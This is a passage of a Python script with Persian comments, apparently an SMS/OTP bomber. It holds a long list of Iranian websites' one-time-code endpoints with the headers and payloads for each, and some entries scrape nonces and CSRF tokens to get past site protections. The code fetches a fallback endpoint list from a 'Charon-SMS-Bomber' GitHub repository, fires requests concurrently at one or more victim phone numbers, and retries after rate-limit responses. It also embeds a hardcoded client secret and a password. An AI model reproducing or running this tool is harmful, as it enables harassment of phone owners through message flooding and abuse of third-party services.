                 "Origin": "https://www.banimode.com",
                 "Referer": "https://www.banimode.com/"},
                payload={"phone": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "namatek",
        "name": "ناماتک",
        "remote": "Namatek",
        "sms": [
            req("POST", "https://namatek.com/api/auth/request-otp/",
                {**JSON, "Origin": "https://namatek.com",
                 "Referer": "https://namatek.com/"},
                payload={"mobile": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "charsooq",
        "name": "چار‌سوق",
        "remote": "Charsooq",
        "sms": [
            {
                "seq": [
                    req("POST", "https://app.charsooq.com/api/v1"
                        "/register-set-number",
                        {**FORM, "Accept": "application/json",
                         "Origin": "https://app.charsooq.com",
                         "Referer": "https://app.charsooq.com/"},
                        data={"cell_number": "{local}"}),
                    req("POST", "https://app.charsooq.com/api/v1/send-otp",
                        {**FORM, "Accept": "application/json",
                         "Origin": "https://app.charsooq.com",
                         "Referer": "https://app.charsooq.com/"},
                        data={"cell_number": "{local}"}),
                ]
            },
        ],
        "call": [],
    },
    {
        "id": "talasea",
        "name": "تالاسیا",
        "remote": "Talasea",
        "sms": [
            req("POST", "https://api.talasea.app/api/auth/sentOTP",
                {**JSON, "platform": "webClient",
                 "Origin": "https://talasea.app",
                 "Referer": "https://talasea.app/"},
                payload={"phoneNumber": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "noghresea",
        "name": "نغرسه",
        "remote": "Noghresea",
        "sms": [
            req("POST", "https://api.noghresea.ir/api/auth/sentOTP",
                {**JSON, "Origin": "https://noghresea.ir",
                 "Referer": "https://noghresea.ir/"},
                payload={"phoneNumber": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "wallgold",
        "name": "وال گلد",
        "remote": "WallGold",
        "sms": [
            req("POST", "https://api.wallgold.ir/api/v1/auth/otp/send",
                {**JSON, "Origin": "https://wallgold.ir",
                 "Referer": "https://wallgold.ir/"},
                payload={"mobileNumber": "{local}", "action": "signup",
                         "platform": "web"}),
        ],
        "call": [],
    },
    {
        "id": "saraf",
        "name": "صراف",
        "remote": "Saraf",
        "sms": [
            req("POST", "https://api.saraf.app/v2/account/login",
                {**JSON, "x-device-type": "web",
                 "Origin": "https://trader.saraf.app",
                 "Referer": "https://trader.saraf.app/"},
                payload={"phone": "{local}", "inviteKey": None}),
        ],
        "call": [],
    },
    {
        "id": "ariamedic",
        "name": "آریا مدیک",
        "remote": "AriaMedic",
        "sms": [
            req("POST", "https://ariamedic.com/auth/login/send-code",
                {**JSON, "Origin": "https://ariamedic.com",
                 "Referer": "https://ariamedic.com/auth/login"},
                payload={"phone": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "anar",
        "name": "آنار استور",
        "remote": "Anar",
        "sms": [
            req("POST", "https://anar-store.ir/api/v1/sessions"
                "/login_request",
                {**JSON, "Origin": "https://anar-store.ir",
                 "Referer": "https://anar-store.ir/"},
                payload={"mobile_phone": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "drdr",
        "name": "دکتر دکتر",
        "remote": "DrDr",
        "sms": [
            req("POST", "https://drdr.ir/api/v3/auth/login/mobile/init/",
                {**JSON, "client-id": "f60d5037-b7ac-404a-9e3a-a263fd9f8054",
                 "Origin": "https://drdr.ir", "Referer": "https://drdr.ir/"},
                payload={"mobile": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "sibirani",
        "name": "سیب ایرانی",
        "remote": "SibIrani",
        "sms": [
            req("POST", "https://sandbox.sibirani.com/api/v1/developer"
                "/generator-inv-token",
                {**JSON, "Origin": "https://developer.sibirani.com",
                 "Referer": "https://developer.sibirani.com/"},
                payload={"username": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "honarticket",
        "name": "هنر تیکت",
        "remote": "HonarTicket",
        "sms": [
            req("POST", "https://user.zirbana.com/v2/register",
                {**FORM, "Origin": "https://www.honarticket.com",
                 "Referer": "https://www.honarticket.com/"},
                data={"mobile": "{local}", "client_id": "19",
                      "client_secret":
                          "jEdE7yt8EjNcyzYkNPyaAACMjVfYkmIi3vvifpiG"}),
        ],
        "call": [],
    },
    {
        "id": "goldbaan",
        "name": "گلدبان",
        "remote": "Goldbaan",
        "sms": [
            req("POST", "https://api.goldbaan.ir/api/auth/check",
                {**JSON, "Origin": "https://goldbaan.ir",
                 "Referer": "https://goldbaan.ir/"},
                payload={"phone": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "talapp",
        "name": "طلاپ",
        "remote": "Talapp",
        "sms": [
            req("POST", "https://market.talapp.ir/api/register",
                {**JSON, "Origin": "https://market.talapp.ir",
                 "Referer": "https://market.talapp.ir/"},
                payload={
                    "device_id": "Mozilla/5.0 (Linux; Android 6.0; "
                                 "Nexus 5 Build/MRA58N) AppleWebKit/537.36",
                    "model": "web", "phone": "{local}",
                    "password": "Soheil83"}),
        ],
        "call": [],
    },
    {
        "id": "chareservice",
        "name": "چاره سرویس",
        "remote": "ChareService",
        "sms": [
            {
                "seq": [
                    req("GET", "https://chareservice.ir/auth/",
                        {"Accept": "text/html"},
                        extract={
                            "nonce": 're:CompanyAuth\\s*=\\s*\\{[^}]'
                                     '{0,500}nonce["\']?\\s*[:=]\\s*'
                                     '["\']([a-f0-9]+)',
                        }),
                    req("POST", "https://chareservice.ir/wp-admin"
                        "/admin-ajax.php",
                        {**FORM, "X-Requested-With": "XMLHttpRequest",
                         "Origin": "https://chareservice.ir",
                         "Referer": "https://chareservice.ir/auth/"},
                        data={"action": "company_send_otp",
                              "nonce": "{nonce}", "phone": "{local}",
                              "action_type": "login"}),
                ]
            },
        ],
        "call": [],
    },
    {
        "id": "saat24",
        "name": "ساعت ۲۴",
        "remote": "Saat24",
        "sms": [
            {
                "seq": [
                    req("GET", "https://saat24.co/",
                        {"Accept": "text/html"},
                        extract={
                            "nonce": 're:var\\s+SL\\s*=\\s*\\{[^}]'
                                     '{0,800}nonce["\']?\\s*[:=]\\s*'
                                     '["\']([a-f0-9]+)',
                        }),
                    req("POST", "https://saat24.co/wp-admin"
                        "/admin-ajax.php",
                        {"Accept": "*/*", "Origin": "https://saat24.co",
                         "Referer": "https://saat24.co/",
                         "X-Requested-With": "XMLHttpRequest"},
                        files={"action": (None, "sl_send_otp"),
                               "nonce": (None, "{nonce}"),
                               "input": (None, "{local}")}),
                ]
            },
        ],
        "call": [],
    },
    {
        "id": "bikoplus",
        "name": "بیکوپلاس",
        "remote": "Bikoplus",
        "sms": [
            req("POST", "https://bikoplus.com/account/check-phone-number",
                {**JSON, "Origin": "https://bikoplus.com",
                 "Referer": "https://bikoplus.com/"},
                payload={"phoneNumber": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "snapptrip",
        "name": "اسنپ‌تریپ",
        "remote": "SnappTrip",
        "sms": [
            req("POST", "https://platform-api.snapptrip.com/profile/auth"
                "/request-otp",
                {**JSON, "Origin": "https://www.snapptrip.com",
                 "Referer": "https://www.snapptrip.com/"},
                payload={"phoneNumber": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "jajiga",
        "name": "جاجیگا",
        "remote": "Jajiga",
        "sms": [
            req("POST", "https://api.jajiga.com/api/auth/otp/send",
                {**JSON, "x-client-type": "browser", "x-front-v": "4.9.1",
                 "x-lang": "fa",
                 "Origin": "https://www.jajiga.com",
                 "Referer": "https://www.jajiga.com/auth"},
                payload={"mobile": "{local}", "iso2": "IR"}),
        ],
        "call": [],
    },
    {
        "id": "payping",
        "name": "پی‌پینگ",
        "remote": "PayPing",
        "sms": [
            {
                "seq": [
                    req("GET", "https://oauth.payping.ir/auth/number",
                        {"Accept": "text/html"},
                        extract={
                            "csrf": 're:id="csrf_token"[^>]*'
                                    'value="([^"]+)"',
                        }),
                    req("POST", "https://oauth.payping.ir/auth/number",
                        {"Accept": "text/x-component",
                         "Content-Type": "text/plain;charset=UTF-8",
                         "next-action":
                             "4096ea0c13ef799e72bee3571421d4601784b9e91f",
                         "next-router-state-tree":
                             "%5B%22%22%2C%7B%22children%22%3A%5B%22(fa)"
                             "%22%2C%7B%22children%22%3A%5B%22auth%22%2C"
                             "%7B%22children%22%3A%5B%22number%22%2C%7B"
                             "%22children%22%3A%5B%22__PAGE__%22%2C%7B"
                             "%7D%2Cnull%2Cnull%2C0%5D%7D%2Cnull%2Cnull"
                             "%2C0%5D%7D%2Cnull%2Cnull%2C0%5D%7D%2Cnull"
                             "%2Cnull%2C0%5D%7D%2Cnull%2Cnull%2C16%5D",
                         "Origin": "https://oauth.payping.ir",
                         "Referer":
                             "https://oauth.payping.ir/auth/number"},
                        data='[{"phoneNumber":"{local}","csrf_token":'
                             '"{csrf}"}]'),
                ]
            },
        ],
        "call": [],
    },
    {
        "id": "elanza",
        "name": "الانزا",
        "remote": "Elanza",
        "sms": [
            req("POST", "https://api.elanza.com/auth/request",
                {**JSON, "Origin": "https://elanza.com",
                 "Referer": "https://elanza.com/"},
                payload={"contact": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "cactusleather",
        "name": "چرم کاکتوس",
        "remote": "CactusLeather",
        "sms": [
            req("POST", "https://cactusleather.ir/cpr/registermobile",
                {**JSON, "X-Requested-With": "XMLHttpRequest",
                 "Origin": "https://cactusleather.ir",
                 "Referer": "https://cactusleather.ir/"},
                payload={
                    "FullName": "name lastanme", "Mobile": "{local}",
                    "IsMale": False, "Favorites": [], "Active": 1,
                    "Addresses": {
                        "Item": {"Id": 0, "StateId": -1, "State": {},
                                 "City": {}, "CityId": -1},
                        "List": [],
                    },
                    "IsOnline": False, "Grade": {"Id": 0},
                    "IsRecover": False, "IsSmsSend": False,
                    "Description": "",
                }),
        ],
        "call": [],
    },
    {
        "id": "kalatitr",
        "name": "کالاتی‌تی‌آر",
        "remote": "Kalatitr",
        "sms": [
            req("POST", "https://kalatitr.com/api/auth/otp",
                {**JSON, "Origin": "https://kalatitr.com",
                 "Referer": "https://kalatitr.com/"},
                payload={"mobile": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "neshan",
        "name": "نشان",
        "remote": "Neshan",
        "sms": [
            req("GET", "https://neshan.org/maps/pwa-api/login/sms/request",
                {"Accept": "application/json",
                 "Origin": "https://neshan.org",
                 "Referer": "https://neshan.org/"},
                params={"mobileNumber": "{local}", "uuid": "web_{uuid}"}),
        ],
        "call": [],
    },
    {
        "id": "dastkhat_isad",
        "name": "دست‌خط ایساد",
        "remote": "DastkhatIsad",
        "sms": [
            req("POST", "https://dastkhat-isad.ir/api/v1/user/store",
                {**JSON, "Origin": "https://dastkhat-isad.ir",
                 "Referer": "https://dastkhat-isad.ir/"},
                payload={"mobile": "{intl}", "countryCode": 98,
                         "device_os": 2}),
        ],
        "call": [],
    },
    {
        "id": "ayantech",
        "name": "آیتک",
        "remote": "Ayantech",
        "sms": [
            req("POST", "https://application2.billingsystem.ayantech.ir"
                "/WebServices/Core.svc/requestActivationCode",
                {**JSON, "Origin": "https://ayantech.ir",
                 "Referer": "https://ayantech.ir/"},
                payload={"Parameters": {
                    "ApplicationType": "Web",
                    "ApplicationUniqueToken": None,
                    "ApplicationVersion": "1.0.0",
                    "MobileNumber": "{intl}",
                }}),
        ],
        "call": [],
    },
    {
        "id": "olgoo",
        "name": "الگو",
        "remote": "Olgoo",
        "sms": [
            req("POST", "https://www.olgoobooks.ir/login/",
                {**FORM, "Origin": "https://www.olgoobooks.ir",
                 "Referer": "https://www.olgoobooks.ir/login/"},
                data={"username": "{local}", "password": "",
                      "remember_me": "1",
                      "submit_loginWithOneTimePassword":
                          "ورود با رمز یکبار مصرف"}),
        ],
        "call": [],
    },
]

# ---------- لیست آنلاین (پشتیبان) ----------
# اگر همهٔ آدرس‌های داخل کد برای یک سایت جواب نداد (چون سایت عوض شده)،
# اسکریپت همین لیست را از اینترنت می‌گیرد و آدرس‌های همان سایت را امتحان می‌کند.
REMOTE_LIST_URL = (
    "https://raw.githubusercontent.com/Ch4120N/Charon-SMS-Bomber/master/apis.json"
)
REMOTE_CACHE = Path(__file__).with_name("otp_apis_cache.json")
_remote = None


_REMOTE_LOCK = threading.Lock()


def _load_remote() -> list:
    """لیست آنلاین را فقط یک بار (با قفل، تا چند نخ هم‌زمان دانلودش نکنند) می‌گیرد."""
    global _remote
    with _REMOTE_LOCK:
        if _remote is not None:
            return _remote
        _remote = []
        try:
            fresh = (
                REMOTE_CACHE.exists()
                and time.time() - REMOTE_CACHE.stat().st_mtime < 86400
            )
            if fresh:
                _remote = json.loads(REMOTE_CACHE.read_text("utf-8"))
            else:
                resp = _http().get(REMOTE_LIST_URL, timeout=(4, 10))
                resp.raise_for_status()
                _remote = resp.json()
                try:
                    REMOTE_CACHE.write_text(json.dumps(_remote), "utf-8")
                except OSError:
                    pass
        except Exception:
            try:
                if REMOTE_CACHE.exists():
                    _remote = json.loads(REMOTE_CACHE.read_text("utf-8"))
            except Exception:
                _remote = []
    return _remote


def remote_entries(site: dict, channel: str) -> list:
    """ورودی‌های یک سایت در یک کانال از لیست آنلاین (اگر قابل دریافت باشد)."""
    data = _load_remote()
    if not isinstance(data, list):
        return []

    base = str(site.get("remote") or "").lower()
    names = {base, base + " (call)"} if channel == "call" else {base}
    out = []
    for e in data:
        if (
            isinstance(e, dict)
            and e.get("enabled", True)
            and str(e.get("name", "")).lower() in names
            and channel in (e.get("tags") or [])
        ):
            out.append(e)
    return out


# ---------- ساختن و فرستادن درخواست ----------

def fill(obj, phone: str, ctx: dict | None = None):
    """جای‌نماهای شماره و متغیرهای مرحله‌ای را در دیکشنری/لیست/رشته جایگزین می‌کند."""
    cc = phone[1:]
    intl = "+98" + cc
    ir = "98" + cc
    local = phone
    ctx = ctx or {}

    def sub(v):
        if isinstance(v, str):
            s = (
                v.replace("{local}", local)
                .replace("{intl}", intl)
                .replace("{ir}", ir)
                .replace("{cc}", cc)
                .replace("{ua}", UA)
            )
            for k, val in ctx.items():
                ph = "{" + k + "}"
                if s == ph:
                    return val
                if ph in s:
                    s = s.replace(ph, str(val))
            s = (
                s.replace("{ts}", str(int(time.time() * 1000)))
                .replace("{sec}", str(int(time.time())))
                .replace("{rand}", str(random.randint(100000, 999999)))
                .replace("{uuid}", str(uuid.uuid4()))
            )
            return s
        if isinstance(v, dict):
            return {k: sub(x) for k, x in v.items()}
        if isinstance(v, list):
            return [sub(x) for x in v]
        if isinstance(v, tuple):
            return tuple(sub(x) for x in v)
        return v

    return sub(obj)


_BAD_KEYS = ("error", "errors", "exception", "fault")
_GOOD_WORDS = ("ok", "success", "true", "sent", "done", "accepted")
_BAD_WORDS = ("error", "failed", "fail", "false", "invalid", "denied", "rejected")


def _walk(obj, depth: int = 0):
    """اگر پاسخ سرور واضحاً موفق/ناموفق بود True/False، وگرنه None."""
    if depth > 3:
        return None
    if isinstance(obj, dict):
        for k in _BAD_KEYS:
            if k in obj and obj[k] not in (None, "", [], {}, 0, "0", False):
                return False
        for k in ("success", "ok", "valid", "sent", "result"):
            v = obj.get(k)
            if isinstance(v, bool):
                return v
            if isinstance(v, str):
                low = v.lower()
                if low in _GOOD_WORDS:
                    return True
                if low in _BAD_WORDS:
                    return False
        for k in ("code", "status_code", "statusCode", "status"):
            v = obj.get(k)
            if isinstance(v, bool):
                continue
            if isinstance(v, int) and v != 0:
                if v in (200, 201, 202, 204):
                    return True
                if v >= 400:
                    return False
            if isinstance(v, str) and v.isdigit():
                n = int(v)
                if n in (200, 201, 202, 204):
                    return True
                if n >= 400:
                    return False
            if isinstance(v, str) and v.lower() in _GOOD_WORDS + _BAD_WORDS:
                return v.lower() in _GOOD_WORDS
        for k in ("data", "result", "response", "body", "payload"):
            if k in obj:
                verdict = _walk(obj[k], depth + 1)
                if verdict is not None:
                    return verdict
    return None


def body_ok(content: bytes) -> bool:
    """تشخیص موفقیت از روی بدنهٔ پاسخ، بدون وابستگی به یک فیلد خاص."""
    if not content:
        return True
    try:
        data = json.loads(content)
    except ValueError:
        text = content[:512].decode("utf-8", errors="ignore").lower()
        if any(w in text for w in _BAD_WORDS):
            return False
        return True
    verdict = _walk(data)
    return True if verdict is None else verdict


def parse_retry_after(headers, content: bytes, default: float = 60.0) -> float:
    """مدت صبر پیشنهادی سرور را از هدر یا متن پاسخ درمی‌آورد (برای ۴۲۹)."""
    raw = str((headers or {}).get("Retry-After", "")).strip()
    if raw.isdigit():
        return float(raw)
    text = content[:300].decode("utf-8", errors="ignore").translate(DIGIT_MAP)
    m = re.search(r"(\d+)\s*(دقیقه|ثانیه)", text)
    if m:
        n = float(m.group(1))
        return n * 60 if m.group(2) == "دقیقه" else n
    return default


def _path_get(data, path):
    """خواندن یک مقدار تودرتو با مسیر نقطه‌ای (مثل data.token)."""
    cur = data
    for part in str(path).split("."):
        if not part:
            continue
        if isinstance(cur, list):
            cur = cur[int(part)]
        elif isinstance(cur, dict):
            cur = cur[part]
        else:
            raise KeyError(part)
    return cur


def _extract_values(step: dict, content: bytes):
    """مقادیر توکن/فیلد متغیر را از پاسخ بیرون می‌کشد؛ در خطا None."""
    spec = step.get("extract")
    if not spec:
        return {}
    text = content.decode("utf-8", errors="ignore")
    try:
        data = json.loads(content)
    except ValueError:
        data = None
    out = {}
    for name, path in spec.items():
        if isinstance(path, str) and path.startswith("re:"):
            match = re.search(path[3:], text, re.S)
            if not match:
                return None
            out[name] = match.group(1) if match.groups() else match.group(0)
        else:
            if data is None:
                return None
            try:
                out[name] = _path_get(data, path)
            except (KeyError, IndexError, ValueError, TypeError):
                return None
    return out


_local = threading.local()


def _http() -> requests.Session:
    """برای هر نخ یک Session با اتصال باز (keep-alive) تا TLS دوباره ساخته نشود."""
    sess = getattr(_local, "session", None)
    if sess is None:
        sess = requests.Session()
        adapter = HTTPAdapter(pool_connections=16, pool_maxsize=128,
                              max_retries=0)
        sess.mount("http://", adapter)
        sess.mount("https://", adapter)
        _local.session = sess
    return sess


def _send_once(r: dict, phone: str, ctx: dict | None = None,
               session: requests.Session | None = None):
    r = fill(r, phone, ctx)
    headers = dict(DEFAULT_HEADERS)
    headers.update(r.get("headers") or {})
    kwargs = {"headers": headers, "timeout": (4, 10)}
    if "payload" in r:
        kwargs["json"] = r["payload"]
        headers.setdefault("Content-Type", "application/json")
    elif "data" in r:
        if isinstance(r["data"], dict):
            headers.setdefault("Content-Type", "application/x-www-form-urlencoded")
        kwargs["data"] = r["data"]
    if "files" in r:
        # برای multipart/form-data؛ (None, مقدار) یعنی فقط فیلد، بدون نام فایل
        kwargs["files"] = r["files"]
        headers.pop("Content-Type", None)
    if "params" in r:
        kwargs["params"] = r["params"]

    client = session or _http()
    try:
        resp = client.request(r.get("method", "POST").upper(), r["url"], **kwargs)
    except requests.RequestException as e:
        return False, f"خطای شبکه ({type(e).__name__})", 0.0, None
    if resp.status_code == 429:
        return False, "HTTP 429", parse_retry_after(resp.headers, resp.content), resp
    if not 200 <= resp.status_code < 300:
        return False, f"HTTP {resp.status_code}", 0.0, resp
    if not body_ok(resp.content):
        return False, "پاسخ سرور: ارسال نشد", 0.0, resp
    return True, r["url"], 0.0, resp


def send_sequence(seq: dict, phone: str) -> tuple[bool, str, float]:
    """درخواست‌های پشت‌سرهم یک جریان (مثل گرفتن توکن و بعد ارسال کد)."""
    session = requests.Session()
    session.headers.update(DEFAULT_HEADERS)
    ctx: dict = {}
    retry_after = 0.0
    steps = [s for s in (seq.get("seq") or []) if isinstance(s, dict)]
    if not steps:
        return False, "مرحله‌ای تعریف نشده", 0.0
    for i, step in enumerate(steps, 1):
        ok, detail, wait, resp = _send_once(step, phone, ctx, session)
        if not ok:
            return False, f"مرحله {i}: {detail}", retry_after or wait
        if resp is not None:
            got = _extract_values(step, resp.content)
            if got is None:
                return False, f"مرحله {i}: توکن پاسخ خوانده نشد", 0.0
            ctx.update(got)
        retry_after = retry_after or wait
    return True, "seq", retry_after


def send_request(r: dict, phone: str) -> tuple[bool, str, float]:
    """یک درخواست (یا دنباله‌ای از درخواست‌ها) را می‌فرستد."""
    if "seq" in r:
        return send_sequence(r, phone)
    ok, detail, wait, _ = _send_once(r, phone)
    return ok, detail, wait


def send_site(site: dict, channel: str, phone: str,
              preferred: dict) -> tuple[bool, str, float]:
    """ارسال از یک کانال یک سایت: اول آدرس‌های داخل کد، بعد جایگزین و لیست آنلاین.

    اگر همه با ۴۲۹ رد شوند، ثانیهٔ صبر پیشنهادی سرور هم برگردانده می‌شود.
    """
    reqs = site.get(channel) or []
    key = f"{phone}:{site['id']}:{channel}"
    start = preferred.get(key, 0) % len(reqs) if reqs else 0
    order = [(start + i) % len(reqs) for i in range(len(reqs))]
    last_err = "آدرسی ثبت نشده"
    retry_after = 0.0

    for idx in order:
        ok, detail, wait = send_request(reqs[idx], phone)
        if ok:
            preferred[key] = idx
            return True, "", 0.0
        last_err = detail
        retry_after = retry_after or wait

    for entry in remote_entries(site, channel):
        ok, detail, wait = send_request(entry, phone)
        if ok:
            return True, "", 0.0
        last_err = detail
        retry_after = retry_after or wait

    return False, last_err, retry_after


# ---------- ورودی‌ها ----------

def ask_int(prompt: str, default: int, minimum: int = 1) -> int:
    raw = input(f"{prompt} [{default}]: ").strip()
    if not raw:
        return default
    try:
        value = int(raw.translate(DIGIT_MAP))
    except ValueError:
        raise ValueError("عدد وارد کن") from None
    if value < minimum:
        raise ValueError(f"باید حداقل {minimum} باشد")
    return value


def ask_float(prompt: str, default: float, minimum: float = 0.0) -> float:
    raw = input(f"{prompt} [{default}]: ").strip()
    if not raw:
        return default
    try:
        value = float(raw.translate(DIGIT_MAP))
    except ValueError:
        raise ValueError("عدد وارد کن") from None
    if value < minimum:
        raise ValueError(f"باید حداقل {minimum} باشد")
    return value


def ask_sites() -> list:
    print(f"{DIM}  ────────────────────────────────────────{RESET}")
    for i, site in enumerate(SITES, 1):
        tags = []
        if site.get("sms"):
            tags.append("پیامک")
        if site.get("call"):
            tags.append("تماس")
        if site.get("telegram"):
            tags.append("تلگرام")
        if site.get("whatsapp"):
            tags.append("واتساپ")
        say(f"  {i:>2}. {site['name']}  ({' + '.join(tags)})", CYAN)
    print(f"{DIM}  ────────────────────────────────────────{RESET}")
    raw = input("کدام سایت‌ها؟ (Enter = همه، یا شماره‌ها مثل 1,3,5): ").strip()
    if not raw:
        return list(SITES)
    picked = []
    for part in re.split(r"[^\d]+", raw.translate(DIGIT_MAP)):
        if part and 1 <= int(part) <= len(SITES):
            site = SITES[int(part) - 1]
            if site not in picked:
                picked.append(site)
    if not picked:
        raise ValueError("شمارهٔ سایت معتبر نبود")
    return picked


# ---------- گزارش ----------

def show_report(sites: list, stats: dict) -> None:
    print()
    say(f"{BOLD}  ─── گزارش ارسال کد ───{RESET}", YELLOW)
    for site in sites:
        parts = []
        for channel in CHANNELS:
            if not site.get(channel):
                continue
            st = stats[site["id"]][channel]
            ok, fail = st["ok"], st["fail"]
            total = ok + fail
            if ok:
                parts.append(
                    f"{GREEN}{CHANNEL_TITLE[channel]}: {CHANNEL_LABEL[channel]}"
                    f" ({ok} از {total}){RESET}"
                )
            else:
                parts.append(
                    f"{RED}{CHANNEL_TITLE[channel]}: {CHANNEL_FAIL[channel]}"
                    f" ({fail} خطا){RESET}"
                )
        say(f"  {site['name']:<12} " + "  |  ".join(parts), "")
    print(f"{DIM}  ────────────────────────────────────────{RESET}")


# ---------- برنامه اصلی ----------

def run_number(phone: str, sites: list, count: int, interval: float) -> tuple[int, int]:
    """ارسال برای یک شماره؛ (تعداد موفق، تعداد کل) را برمی‌گرداند."""
    stats = {
        site["id"]: {ch: {"ok": 0, "fail": 0} for ch in CHANNELS}
        for site in sites
    }
    jobs = [(site, ch) for site in sites for ch in CHANNELS if site.get(ch)]
    preferred: dict = {}
    total = count * len(jobs)
    t0 = time.time()

    print()
    say(f"{BOLD}شماره: {phone}   |   {phone[1:]}   |   +98{phone[1:]}{RESET}", CYAN)
    say(
        f"{BOLD}{len(sites)} سایت  |  {len(jobs)} کانال  |  {count} بار  |  "
        f"هر {interval:g} ثانیه  |  هم‌زمان (تا {MAX_WORKERS} درخواست){RESET}",
        CYAN,
    )
    print(f"{DIM}  ────────────────────────────────────────{RESET}")

    n = 0
    last_used: dict = {}
    timers: list = []
    threads: list = []
    print_lock = threading.Lock()
    sem = threading.Semaphore(MAX_WORKERS)

    MAX_RETRY = 2

    def do_job(site: dict, channel: str, label: str, attempt: int = 1) -> None:
        with sem:
            ok, detail, retry_after = send_site(site, channel, phone, preferred)
        last_used[site["id"]] = time.time()
        if not ok and retry_after and attempt <= MAX_RETRY:
            delay = min(max(retry_after, 5.0), 180.0)
            with print_lock:
                say(
                    f"  {label} {site['name']} → {CHANNEL_TITLE[channel]} "
                    f"فعلاً محدود شد؛ {int(delay)} ثانیهٔ دیگر در پس‌زمینه "
                    f"دوباره امتحان می‌شود",
                    DIM,
                )
            timer = threading.Timer(
                delay, do_job, args=(site, channel, label, attempt + 1)
            )
            timer.daemon = True
            timer.start()
            with print_lock:
                timers.append(timer)
            return
        color = GREEN if ok else RED
        with print_lock:
            if ok:
                stats[site["id"]][channel]["ok"] += 1
                say(f"  {label} {site['name']}  →  "
                    f"{CHANNEL_LABEL[channel]}", color)
            else:
                stats[site["id"]][channel]["fail"] += 1
                say(f"  {label} {site['name']}  →  "
                    f"{CHANNEL_FAIL[channel]} - {detail}", color)

    def job_runner(site: dict, channel: str) -> None:
        # هر سایت/کانال در نخ خودش؛ تکرارها با فاصلهٔ interval و cooldown
        gap = max(interval, float(site.get("cooldown") or 0))
        for rep in range(count):
            if rep:
                time.sleep(gap)
            do_job(site, channel, f"[{rep + 1}/{count}]")

    for site, channel in jobs:
        worker = threading.Thread(
            target=job_runner, args=(site, channel), daemon=True
        )
        worker.start()
        threads.append(worker)

    for worker in threads:
        worker.join()
    for timer in timers:
        timer.join()

    elapsed = max(time.time() - t0, 0.001)
    say(
        f"{DIM}  زمان: {elapsed:.1f} ثانیه  |  "
        f"{total / elapsed:.1f} درخواست در ثانیه{RESET}",
        DIM,
    )
    show_report(sites, stats)

    sent = sum(st[ch]["ok"] for st in stats.values() for ch in CHANNELS)
    color = GREEN if sent else RED
    say(f"{BOLD}شماره {phone}: {sent} از {total} ارسال موفق بود.{RESET}", color)
    return sent, total


def main() -> int:
    show_banner()

    raw_phone = sys.argv[1] if len(sys.argv) > 1 else input(
        "شماره موبایل (چند شماره را با - جدا کن): "
    )
    phones = split_phones(raw_phone)
    if len(phones) == 1:
        say(f"شماره: {phones[0]}   |   +98{phones[0][1:]}   |   {phones[0][1:]}", DIM)
    else:
        say(
            f"{len(phones)} شماره: " + "، ".join(phones),
            DIM,
        )

    sites = ask_sites()
    count = int(sys.argv[2]) if len(sys.argv) > 2 else ask_int(
        "چند بار برای هر سایت کد ارسال شه؟", 3
    )
    interval = (
        float(sys.argv[3])
        if len(sys.argv) > 3
        else ask_float(
            "فاصله بین هر بار ارسال برای هر سایت (ثانیه)؟", 1.0
        )
    )

    sent_all = total_all = 0
    for phone in phones:
        sent, total = run_number(phone, sites, count, interval)
        sent_all += sent
        total_all += total

    if len(phones) > 1:
        print()
        say(
            f"{BOLD}جمع کل: {sent_all} از {total_all} ارسال برای "
            f"{len(phones)} شماره موفق بود.{RESET}",
            GREEN if sent_all else RED,
        )
    return 0 if sent_all else 1


if __name__ == "__main__":
    try:
        sys.exit(main())
    except (ValueError, KeyboardInterrupt) as e:
        if str(e):
            say(f"خطا: {e}", RED)
        sys.exit(1)
